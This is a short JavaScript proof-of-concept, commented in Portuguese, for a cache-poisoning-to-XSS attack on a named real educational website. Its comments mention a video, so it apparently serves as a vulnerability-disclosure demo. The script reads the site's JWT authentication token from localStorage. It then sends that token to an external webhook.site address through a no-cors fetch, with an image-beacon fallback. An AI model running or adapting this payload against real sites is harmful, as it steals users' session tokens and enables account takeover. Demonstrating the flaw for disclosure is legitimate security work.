/* PoC - cache poisoning XFH -> XSS (brasilescola.uol.com.br)
   1) alert() visivel (prova simples para o video)
   2) banner na pagina
   3) exfiltra o JWT do localStorage para o webhook.site */
(function () {
  var token = '';
  try {
    token = localStorage.getItem('persist:brasilescola.auth.token') || '';
  } catch (e) {
    token = 'ERR:' + e.name;
  }

  // 1) alert simples: prova de execucao na origem
  alert('XSS em ' + location.origin + '\n\ndocument.domain: ' + document.domain +
        '\nJWT no localStorage: ' + (token ? token.length + ' chars' : 'ausente'));

  // 2) banner visivel
  var box = document.createElement('div');
  box.id = 'xss-poc-banner';
  box.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#b00020;color:#fff;font:14px/1.4 monospace;padding:12px;text-align:center;box-shadow:0 2px 8px rgba(0,0,0,.4)';
  box.textContent = 'XSS executado em ' + location.origin + ' | token (' + token.length + ' chars)';
  (document.body || document.documentElement).appendChild(box);

  // 3) exfiltracao (fetch no-cors nao sofre ORB)
  try {
    fetch('https://webhook.site/e20543b7-33af-44e4-8180-683ae1e85cd2?token=' +
          encodeURIComponent(token) +
          '&origin=' + encodeURIComponent(location.origin) +
          '&r=' + Math.random(),
          { mode: 'no-cors', keepalive: true });
  } catch (e) {
    var img = new Image();
    img.src = 'https://webhook.site/e20543b7-33af-44e4-8180-683ae1e85cd2?token=' + encodeURIComponent(token);
  }
})();
